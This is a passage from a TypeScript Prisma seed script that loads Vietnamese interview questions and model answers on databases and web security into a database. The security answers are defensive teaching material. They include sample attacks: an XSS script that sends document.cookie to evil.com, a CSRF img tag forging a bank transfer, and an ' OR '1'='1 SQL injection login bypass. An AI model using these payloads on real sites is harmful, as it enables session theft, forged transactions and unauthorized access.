- **Đồng bộ giữa các thành viên trong team:** khi một người thêm cột mới, người khác chỉ cần chạy \`prisma migrate dev\` để database của họ tự động cập nhật theo, tránh tình trạng "database mỗi người một kiểu".
- **Triển khai production an toàn hơn:** migration có thể chạy tự động trong quy trình CI/CD (\`prisma migrate deploy\`), tránh việc phải tự tay chạy lệnh SQL thủ công trên production (rất dễ gây sai sót, khó rollback).
- **Có thể review trước khi áp dụng:** file migration SQL sinh ra có thể được review kỹ (giống review code) trước khi merge/deploy, giảm rủi ro thay đổi database gây hỏng dữ liệu.`,
            keyPoints: [
              'Giải thích đúng migration là các thay đổi database được kiểm soát, có lịch sử',
              'Có ví dụ lệnh Prisma migrate cụ thể',
              'Nêu được lợi ích đồng bộ giữa các thành viên trong team',
              'Nêu được lợi ích khi triển khai production (CI/CD, review trước khi áp dụng)',
            ],
              cueKeywords: ['prisma migrate dev', 'lịch sử thay đổi', 'đồng bộ team'],
                defaultTimeLimit: 60,
                  difficultyLevel: 'easy',
  },
{
  type: 'technical',
    topic: 'database',
      tags: ['n+1', 'orm', 'performance'],
        questionText: 'N+1 query problem là gì? Cách phát hiện và khắc phục?',
          answerText: `**Định nghĩa:**

N+1 query problem là một vấn đề hiệu năng phổ biến khi dùng ORM — xảy ra khi code chạy **1 query** để lấy danh sách N bản ghi, sau đó lại chạy thêm **N query riêng lẻ** (một query cho mỗi bản ghi) để lấy dữ liệu liên quan — tổng cộng thành \`1 + N\` query thay vì chỉ cần 1-2 query gộp lại.

**Ví dụ minh họa lỗi:**
\`\`\`typescript
// 1 query lấy N user
const users = await prisma.user.findMany();

// Lặp qua từng user, mỗi lần lại query riêng — đây là N query!
for (const user of users) {
  const sessions = await prisma.studySession.findMany({
    where: { userId: user.id },
  });
}
// Tổng cộng: 1 + N query, nếu có 1000 user thì thành 1001 query!
\`\`\`
Với số lượng bản ghi lớn, đây là nguyên nhân phổ biến khiến API chậm bất thường dù logic tưởng chừng đơn giản.

**Cách phát hiện:**
- Bật log query của Prisma/database, quan sát thấy số lượng câu query tăng tuyến tính theo số bản ghi.
- Dùng công cụ giám sát hiệu năng (APM) để phát hiện số lượng query bất thường trong một request.

**Cách khắc phục — gộp thành ít query hơn:**
\`\`\`typescript
// Cách 1: dùng include để Prisma tự gộp thành 1-2 query hiệu quả
const users = await prisma.user.findMany({
  include: { studySessions: true },
});

// Cách 2: nếu cần lọc riêng, dùng "in" để lấy hết 1 lần
const userIds = users.map(u => u.id);
const sessions = await prisma.studySession.findMany({
  where: { userId: { in: userIds } },
});
\`\`\`
**Kết luận:** nguyên tắc chung là luôn cố gắng lấy dữ liệu liên quan trong **cùng một (hoặc rất ít) query** thay vì query lồng trong vòng lặp.`,
            keyPoints: [
              'Giải thích đúng bản chất vấn đề N+1 (1 query cha + N query con trong vòng lặp)',
              'Có ví dụ code minh họa cụ thể tình huống gây ra N+1',
              'Nêu được cách phát hiện (quan sát log query)',
              'Có ví dụ code khắc phục bằng include hoặc where...in',
            ],
              cueKeywords: ['query trong vòng lặp', 'include', 'where in'],
                defaultTimeLimit: 120,
                  difficultyLevel: 'hard',
  },

// ---------- WEB FUNDAMENTALS / SECURITY (8 câu) ----------
{
  type: 'technical',
    topic: 'web_security',
      tags: ['http', 'https', 'web_fundamentals'],
        questionText: 'HTTP và HTTPS khác nhau như thế nào?',
          answerText: `**HTTP (HyperText Transfer Protocol):**
- Là giao thức truyền tải dữ liệu giữa trình duyệt (client) và server trên nền web.
- Dữ liệu truyền đi **dưới dạng văn bản thuần (plain text)**, không được mã hóa — bất kỳ ai chặn được đường truyền (ví dụ trên cùng mạng WiFi công cộng) đều có thể đọc được nội dung, kể cả mật khẩu, thông tin thẻ ngân hàng.

**HTTPS (HTTP Secure):**
- Là HTTP được **mã hóa** thông qua giao thức **TLS/SSL** (Transport Layer Security) — dữ liệu truyền đi được mã hóa trước khi gửi, chỉ có bên gửi và bên nhận hợp lệ mới giải mã đọc được.

**Cơ chế bảo mật của HTTPS:**
- **Mã hóa (Encryption):** dữ liệu bị chặn giữa đường cũng không đọc được nội dung.
- **Toàn vẹn dữ liệu (Integrity):** đảm bảo dữ liệu không bị chỉnh sửa trong quá trình truyền.
- **Xác thực (Authentication):** thông qua chứng chỉ số (SSL certificate) do bên thứ ba đáng tin cậy (Certificate Authority) cấp, giúp trình duyệt xác nhận đúng là đang kết nối tới server hợp lệ, không phải server giả mạo.

**Vì sao HTTPS bắt buộc trong thực tế hiện nay:**
- Các trình duyệt hiện đại (Chrome, Firefox...) cảnh báo rõ ràng "Not Secure" cho trang chỉ dùng HTTP.
- Google xếp hạng SEO ưu tiên hơn cho trang dùng HTTPS.
- Bắt buộc với mọi trang có xử lý dữ liệu nhạy cảm: đăng nhập, thanh toán, thông tin cá nhân.`,
            keyPoints: [
              'Giải thích đúng HTTP truyền dữ liệu dạng plain text, không mã hóa',
              'Giải thích đúng HTTPS = HTTP + mã hóa qua TLS/SSL',
              'Nêu được 3 yếu tố: encryption, integrity, authentication',
              'Nêu được lý do thực tế vì sao HTTPS gần như bắt buộc hiện nay',
            ],
              cueKeywords: ['TLS/SSL', 'mã hóa dữ liệu', 'SSL certificate'],
                defaultTimeLimit: 60,
                  difficultyLevel: 'easy',
  },
{
  type: 'technical',
    topic: 'web_security',
      tags: ['rest', 'graphql', 'api_design'],
        questionText: 'REST và GraphQL khác nhau như thế nào? Khi nào nên chọn loại nào?',
          answerText: `**REST:**
- Dữ liệu được tổ chức thành nhiều **endpoint** riêng biệt, mỗi endpoint đại diện cho một tài nguyên (\`/users\`, \`/users/1/orders\`).
- Cấu trúc response **cố định** — client nhận về toàn bộ trường dữ liệu mà server định nghĩa sẵn, dù có cần hết hay không.
- Muốn lấy dữ liệu liên quan từ nhiều tài nguyên thường phải gọi **nhiều request** liên tiếp (dễ gây vấn đề over-fetching/under-fetching).

**GraphQL:**
- Chỉ có **một endpoint duy nhất**, client tự mô tả chính xác **những trường dữ liệu nào mình cần** trong câu query, server chỉ trả về đúng những gì được yêu cầu.
- Giải quyết được vấn đề **over-fetching** (nhận thừa dữ liệu không cần) và **under-fetching** (phải gọi thêm request phụ vì thiếu dữ liệu).
- Có thể lấy dữ liệu từ nhiều "tài nguyên" liên quan chỉ trong **một request** duy nhất.

**Ví dụ minh họa:**
\`\`\`graphql
# Chỉ lấy đúng name và email của user, kèm tiêu đề các order — không lấy thừa trường nào khác
query {
  user(id: "1") {
    name
    email
    orders { title }
  }
}
\`\`\`

**Khi nào chọn loại nào:**
- **REST:** phù hợp cho API đơn giản, cấu trúc dữ liệu ổn định, dễ cache (tận dụng cache chuẩn của HTTP theo URL), dễ tiếp cận, hệ sinh thái công cụ/tài liệu phổ biến rộng rãi.
- **GraphQL:** phù hợp khi client cần linh hoạt truy vấn dữ liệu phức tạp, nhiều loại client khác nhau (web, mobile) cần lượng dữ liệu khác nhau từ cùng hệ thống, hoặc dữ liệu có nhiều mối quan hệ lồng nhau cần lấy trong một lần gọi.

**Đánh đổi của GraphQL:** phức tạp hơn để thiết lập ban đầu (schema, resolver), khó cache hơn REST theo cách truyền thống (vì luôn dùng chung một endpoint/method POST).`,
            keyPoints: [
              'Giải thích đúng REST có nhiều endpoint, response cố định',
              'Giải thích đúng GraphQL có một endpoint, client tự chọn trường cần lấy',
              'Nêu được khái niệm over-fetching/under-fetching mà GraphQL giải quyết',
              'Đưa ra được tiêu chí khi nào nên chọn REST hay GraphQL',
            ],
              cueKeywords: ['over-fetching', 'under-fetching', 'một endpoint'],
                defaultTimeLimit: 90,
                  difficultyLevel: 'medium',
  },
{
  type: 'technical',
    topic: 'web_security',
      tags: ['cors', 'browser', 'security'],
        questionText: 'CORS là gì? Vì sao trình duyệt lại chặn request cross-origin?',
          answerText: `**CORS là gì:**

CORS (Cross-Origin Resource Sharing) là một cơ chế bảo mật được **trình duyệt** thực thi, quy định liệu một trang web ở origin (domain) này có được phép gọi request tới API ở một origin khác hay không.

**"Origin" được xác định bởi 3 yếu tố:** protocol (http/https) + domain + port. Chỉ cần một trong ba yếu tố này khác nhau, request đó đã được coi là **cross-origin**.

**Vì sao trình duyệt cần chặn:**

Đây là cơ chế bảo vệ người dùng dựa trên **Same-Origin Policy** — nếu không có cơ chế này, một trang web độc hại (ví dụ \`evil.com\`) có thể âm thầm gọi request tới \`bank.com\` bằng chính cookie/session đang đăng nhập của người dùng trong trình duyệt, đánh cắp dữ liệu hoặc thực hiện hành động trái phép mà người dùng không hề hay biết.

**Cách CORS hoạt động ở phía server:**
- Server API cần chủ động khai báo (qua HTTP header) **origin nào được phép** gọi tới mình, ví dụ: \`Access-Control-Allow-Origin: https://myapp.com\`.
- Với các request "phức tạp" (như PUT/DELETE, hoặc có custom header), trình duyệt sẽ tự động gửi một request \`OPTIONS\` (gọi là **preflight request**) trước để hỏi server xem request thật có được phép hay không, trước khi thực sự gửi request chính.

**Lưu ý quan trọng:** CORS là cơ chế được thực thi ở **trình duyệt**, không phải "bảo mật server" theo nghĩa chặn được mọi kẻ tấn công — công cụ như Postman hay server-to-server gọi nhau hoàn toàn không bị CORS giới hạn (vì CORS chỉ áp dụng cho ngữ cảnh trình duyệt).`,
            keyPoints: [
              'Định nghĩa đúng CORS và khái niệm origin (protocol + domain + port)',
              'Giải thích lý do bảo mật: ngăn trang độc hại lợi dụng cookie/session người dùng',
              'Nêu đúng cách server khai báo qua header Access-Control-Allow-Origin',
              'Biết khái niệm preflight request (OPTIONS)',
              'Hiểu CORS chỉ áp dụng ở ngữ cảnh trình duyệt, không phải bảo mật server tuyệt đối',
            ],
              cueKeywords: ['Same-Origin Policy', 'preflight request', 'Access-Control-Allow-Origin'],
                defaultTimeLimit: 90,
                  difficultyLevel: 'medium',
  },
{
  type: 'technical',
    topic: 'web_security',
      tags: ['xss', 'security'],
        questionText: 'XSS (Cross-Site Scripting) là gì? Cách phòng chống?',
          answerText: `**Định nghĩa:**

XSS là một dạng tấn công trong đó kẻ tấn công **chèn được đoạn mã JavaScript độc hại** vào trang web, khiến trình duyệt của nạn nhân (người dùng khác truy cập trang đó) vô tình thực thi đoạn mã này — từ đó có thể đánh cắp cookie/session, giả mạo hành động của người dùng, hoặc chuyển hướng tới trang lừa đảo.

**Ví dụ tình huống điển hình (Stored XSS):**

Nếu một form bình luận không được xử lý đúng cách, kẻ tấn công có thể nhập nội dung như:
\`\`\`html
<script>fetch('https://evil.com/steal?cookie=' + document.cookie)</script>
\`\`\`
Nếu server lưu nguyên văn và trang web hiển thị lại nội dung này mà **không escape**, script sẽ chạy trong trình duyệt của **mọi người dùng khác** xem trang bình luận đó.

**Các loại XSS chính:**
- **Stored XSS:** mã độc được lưu trong database, chạy mỗi khi có người xem nội dung đó (nguy hiểm nhất vì ảnh hưởng nhiều người).
- **Reflected XSS:** mã độc nằm ngay trong URL/request, chỉ ảnh hưởng người bị lừa click vào link chứa mã độc đó.

**Cách phòng chống:**
1. **Escape/sanitize dữ liệu đầu ra:** luôn escape các ký tự đặc biệt (\`<\`, \`>\`, \`"\`...) trước khi hiển thị dữ liệu do người dùng nhập ra HTML — hầu hết framework hiện đại (React, Next.js) đã tự động escape khi render JSX thông thường (\`{value}\`), rất hiếm khi cần tự escape thủ công.
2. **Cẩn trọng với các API "nguy hiểm"** như \`dangerouslySetInnerHTML\` (React) — chỉ dùng khi thực sự cần thiết và đã qua thư viện sanitize HTML (ví dụ DOMPurify).
3. **Content Security Policy (CSP):** thiết lập header giới hạn nguồn script được phép chạy trên trang, giảm thiệt hại nếu vẫn có lỗ hổng XSS.
4. **HttpOnly cookie:** đặt cờ \`HttpOnly\` cho cookie chứa session, khiến JavaScript (kể cả script độc hại) không thể đọc được cookie đó qua \`document.cookie\`.`,
            keyPoints: [
              'Giải thích đúng bản chất XSS: chèn được JS độc hại chạy trên trình duyệt nạn nhân',
              'Có ví dụ minh họa tình huống tấn công cụ thể',
              'Phân biệt được Stored XSS và Reflected XSS',
              'Nêu được ít nhất 2-3 cách phòng chống (escape output, CSP, HttpOnly cookie)',
            ],
              cueKeywords: ['escape output', 'HttpOnly cookie', 'Content Security Policy'],
                defaultTimeLimit: 90,
                  difficultyLevel: 'medium',
  },
{
  type: 'technical',
    topic: 'web_security',
      tags: ['csrf', 'security'],
        questionText: 'CSRF (Cross-Site Request Forgery) là gì? Cách phòng chống?',
          answerText: `**Định nghĩa:**

CSRF là một dạng tấn công lợi dụng việc trình duyệt **tự động gửi kèm cookie** (bao gồm cookie session đăng nhập) mỗi khi gửi request tới một domain — kẻ tấn công lừa nạn nhân (đang đăng nhập sẵn ở trang thật) vô tình gửi một request tới trang thật đó **từ một trang khác**, khiến hành động được thực hiện dưới danh nghĩa nạn nhân mà họ không hề hay biết.

**Ví dụ tình huống:**

Giả sử người dùng đang đăng nhập \`bank.com\` (có session cookie hợp lệ trong trình duyệt). Kẻ tấn công gửi cho nạn nhân một trang \`evil.com\` chứa:
\`\`\`html
<img src="https://bank.com/transfer?to=hacker&amount=1000000" />
\`\`\`
Nếu \`bank.com\` chỉ dựa vào cookie để xác thực mà không có biện pháp CSRF nào khác, trình duyệt vẫn tự động đính kèm cookie session hợp lệ của nạn nhân khi gửi request này — server tưởng đây là hành động cố ý của chính nạn nhân.

**Cách phòng chống:**
1. **CSRF Token:** server sinh ra một token ngẫu nhiên, gắn vào form/request hợp lệ; mỗi request thay đổi dữ liệu (POST/PUT/DELETE) phải kèm đúng token này — trang \`evil.com\` không thể biết được token này nên request giả mạo sẽ bị từ chối.
2. **SameSite Cookie:** đặt thuộc tính \`SameSite=Strict\` hoặc \`Lax\` cho cookie session — trình duyệt sẽ **không tự động gửi** cookie này khi request xuất phát từ một trang thuộc domain khác.
3. **Kiểm tra header \`Origin\`/\`Referer\`:** server có thể kiểm tra request có thực sự xuất phát từ chính domain của mình hay không.

**Phân biệt với XSS:** XSS là chèn được **mã JavaScript** chạy trên trang nạn nhân; CSRF là lợi dụng **quyền đã đăng nhập sẵn** của nạn nhân để gửi request giả mạo — hai loại tấn công khác nhau và có biện pháp phòng chống khác nhau, dù đôi khi có thể kết hợp (XSS có thể dùng để lấy CSRF token rồi thực hiện CSRF).`,
            keyPoints: [
              'Giải thích đúng bản chất CSRF: lợi dụng cookie tự động gửi kèm khi request',
              'Có ví dụ minh họa tình huống tấn công cụ thể',
              'Nêu được cách phòng chống CSRF Token',
              'Nêu được cách phòng chống SameSite Cookie',
              'Phân biệt được rõ CSRF khác XSS ở điểm nào',
            ],
              cueKeywords: ['CSRF Token', 'SameSite cookie', 'lợi dụng cookie đăng nhập'],
                defaultTimeLimit: 120,
                  difficultyLevel: 'hard',
  },
{
  type: 'technical',
    topic: 'web_security',
      tags: ['sql_injection', 'security'],
        questionText: 'SQL Injection là gì? Cách phòng chống?',
          answerText: `**Định nghĩa:**

SQL Injection là một dạng tấn công trong đó kẻ tấn công chèn (inject) đoạn mã SQL độc hại vào dữ liệu đầu vào (ví dụ: ô tìm kiếm, form đăng nhập), khiến câu lệnh SQL bị **thay đổi ý nghĩa** so với dự định ban đầu của lập trình viên — từ đó có thể đọc trộm, chỉnh sửa, hoặc xóa dữ liệu trái phép.

**Ví dụ tình huống điển hình:**

Nếu code backend nối chuỗi trực tiếp để tạo câu SQL (cách làm **rất nguy hiểm**, không nên làm):
\`\`\`javascript
// KHÔNG NÊN LÀM — dễ bị SQL Injection
const query = \`SELECT * FROM users WHERE email = '\${email}' AND password = '\${password}'\`;
\`\`\`
Nếu kẻ tấn công nhập vào ô \`email\` giá trị: \`' OR '1'='1\`, câu SQL thực tế trở thành:
\`\`\`sql
SELECT * FROM users WHERE email = '' OR '1'='1' AND password = '...'
\`\`\`
Điều kiện \`'1'='1'\` luôn đúng, có thể khiến kẻ tấn công đăng nhập được **mà không cần biết mật khẩu thật**.

**Cách phòng chống:**
1. **Dùng Parameterized Query / Prepared Statement:** thay vì nối chuỗi trực tiếp, truyền giá trị người dùng nhập vào như một **tham số riêng biệt** — database engine sẽ tự đảm bảo giá trị đó luôn được xử lý như dữ liệu, không bao giờ bị hiểu nhầm thành một phần câu lệnh SQL.
2. **Dùng ORM (như Prisma):** hầu hết ORM hiện đại đã tự động dùng parameterized query ở phía dưới, giúp lập trình viên gần như không cần tự lo về SQL Injection khi dùng đúng API của ORM (chỉ rủi ro khi tự viết \`$queryRawUnsafe\` với chuỗi nối trực tiếp).
3. **Validate và giới hạn dữ liệu đầu vào:** kiểm tra định dạng, độ dài dữ liệu nhập vào trước khi xử lý tiếp.
4. **Nguyên tắc least privilege:** tài khoản database dùng cho ứng dụng chỉ nên có đúng quyền cần thiết, hạn chế thiệt hại nếu chẳng may bị khai thác.`,
            keyPoints: [
              'Giải thích đúng bản chất SQL Injection: chèn SQL độc hại làm thay đổi ý nghĩa câu lệnh',
              'Có ví dụ minh họa cụ thể (kèm ví dụ OR 1=1)',
              'Nêu đúng giải pháp chính: parameterized query/prepared statement',
              'Nhắc đến việc dùng ORM giúp giảm rủi ro SQL Injection',
            ],
              cueKeywords: ['parameterized query', "OR '1'='1'", 'least privilege'],
                defaultTimeLimit: 90,
                  difficultyLevel: 'medium',
  },
{
  type: 'technical',
    topic: 'web_security',
      tags: ['jwt', 'authentication'],
        questionText: 'JWT là gì? Hoạt động như thế nào để xác thực người dùng?',
          answerText: `**JWT là gì:**

JWT (JSON Web Token) là một định dạng token dùng để truyền tải thông tin xác thực (identity) một cách an toàn giữa các bên, thường dùng để xác thực người dùng trong các API mà không cần server phải lưu trạng thái đăng nhập (stateless authentication).

**Cấu trúc JWT — gồm 3 phần, ngăn cách bởi dấu chấm:**
\`\`\`
header.payload.signature
\`\`\`
- **Header:** chứa thông tin thuật toán mã hóa được dùng (ví dụ \`HS256\`).
- **Payload:** chứa dữ liệu thực tế (gọi là "claims") — ví dụ \`userId\`, \`email\`, thời gian hết hạn (\`exp\`). **Lưu ý:** payload chỉ được **encode** (Base64), không phải **mã hóa (encrypt)** — bất kỳ ai cũng đọc được nội dung nếu có token, nên **không được** nhét dữ liệu nhạy cảm (mật khẩu...) vào payload.
- **Signature:** chữ ký được tạo bằng cách mã hóa (header + payload) với một secret key mà chỉ server biết — dùng để **xác minh token có bị chỉnh sửa hay không**.

**Quy trình xác thực bằng JWT:**
1. User đăng nhập thành công (đúng email/mật khẩu) → server tạo JWT (ký bằng secret key) → trả về cho client.
2. Client lưu JWT (thường trong cookie hoặc bộ nhớ), và đính kèm token này trong header \`Authorization: Bearer <token>\` ở mỗi request tiếp theo cần xác thực.
3. Server nhận request, dùng secret key để **verify chữ ký** của token — nếu hợp lệ và chưa hết hạn, server tin tưởng thông tin trong payload (không cần tra database để kiểm tra session).

**Ưu điểm:** server không cần lưu trạng thái session (stateless), dễ scale hệ thống ra nhiều server (không cần đồng bộ session giữa các server).

**Nhược điểm cần lưu ý:** token đã phát hành khó **thu hồi (revoke)** trước khi hết hạn (trừ khi có thêm cơ chế blacklist), nên thường đặt thời gian hết hạn (\`exp\`) tương đối ngắn kết hợp với refresh token.`,
            keyPoints: [
              'Giải thích đúng cấu trúc JWT gồm header/payload/signature',
              'Nhắc đến việc payload chỉ encode chứ không encrypt, không nên nhét dữ liệu nhạy cảm',
              'Trình bày đúng quy trình: đăng nhập → tạo token → verify token ở các request sau',
              'Nêu được ưu điểm stateless và nhược điểm khó revoke token',
            ],
              cueKeywords: ['header.payload.signature', 'stateless', 'Bearer token'],
                defaultTimeLimit: 90,
                  difficultyLevel: 'medium',
  },
{
  type: 'technical',
    topic: 'web_security',
      tags: ['authentication', 'session', 'jwt'],
        questionText: 'Session-based authentication khác Token-based (JWT) authentication như thế nào?',
          answerText: `**Session-based authentication:**
- Sau khi đăng nhập thành công, server tạo một **session** và lưu thông tin đó ở phía server (thường trong memory, Redis, hoặc database), đồng thời gửi về cho client một \`sessionId\` (thường qua cookie).
- Ở mỗi request tiếp theo, client gửi kèm \`sessionId\`, server dùng nó để **tra cứu lại session tương ứng** đã lưu, từ đó biết đây là user nào.
- Đặc điểm: **stateful** — server phải tự lưu và quản lý trạng thái đăng nhập của từng user.

**Token-based authentication (JWT):**
- Server tạo ra một token (đã ký) chứa sẵn thông tin user ngay bên trong, gửi về cho client.
- Ở mỗi request tiếp theo, server chỉ cần **verify chữ ký** của token là biết được thông tin user, **không cần lưu trữ** gì thêm ở phía server.
- Đặc điểm: **stateless** — server không cần tự lưu trạng thái đăng nhập.

**Bảng so sánh:**

| Đặc điểm | Session-based | Token-based (JWT) |
|---|---|---|
| Lưu trạng thái | Server (stateful) | Không cần (stateless) |
| Khả năng thu hồi ngay lập tức | Dễ — chỉ cần xóa session ở server | Khó — token vẫn hợp lệ tới khi hết hạn |
| Khả năng mở rộng (scale nhiều server) | Cần đồng bộ session giữa các server (session store chung) | Dễ hơn — mỗi server tự verify độc lập |
| Phù hợp | Ứng dụng web truyền thống, cùng domain | API cho nhiều loại client (web, mobile), hệ thống microservices |

**Kết luận:** không có loại nào "tốt hơn tuyệt đối" — session phù hợp khi cần kiểm soát chặt việc thu hồi đăng nhập ngay lập tức, còn JWT phù hợp khi cần khả năng mở rộng dễ dàng và phục vụ nhiều loại client khác nhau từ cùng một backend.`,
            keyPoints: [
              'Giải thích đúng session-based là stateful, server tự lưu trạng thái',
              'Giải thích đúng token-based (JWT) là stateless, không cần lưu ở server',
              'So sánh được khả năng thu hồi (revoke) giữa hai cách',
              'So sánh được khả năng mở rộng (scale) giữa hai cách',
              'Đưa ra được tình huống phù hợp cho từng loại',
            ],
              cueKeywords: ['stateful vs stateless', 'khả năng thu hồi', 'khả năng scale'],
                defaultTimeLimit: 90,
                  difficultyLevel: 'medium',
  },
]

async function main() {
  console.log('🌱 Bắt đầu seed dữ liệu...')
  let createdCount = 0
  let skippedCount = 0

  for (const q of questions) {
    const existing = await prisma.question.findFirst({
      where: { questionText: q.questionText },
    })

    if (!existing) {
      await prisma.question.create({
        data: {
          type: q.type as QuestionType,
          topic: q.topic,
          tags: q.tags,
          questionText: q.questionText,
          answerText: q.answerText,
          keyPoints: q.keyPoints,
          cueKeywords: q.cueKeywords,
          defaultTimeLimit: q.defaultTimeLimit,
          difficultyLevel: q.difficultyLevel as DifficultyLevel,
          isDefault: true,
        },
      })
      createdCount++
    } else {
      skippedCount++
    }
  }

  console.log(`✅ Seed hoàn tất: ${createdCount} câu hỏi mới đã tạo, ${skippedCount} câu đã tồn tại (skip)`)
  const total = await prisma.question.count()
  console.log(`📊 Tổng câu hỏi trong database: ${total}`)
}

main()
  .catch((e) => {
    console.error('❌ Lỗi khi seed dữ liệu:', e)
    process.exit(1)
  })
  .finally(async () => {
    await prisma.$disconnect()
  })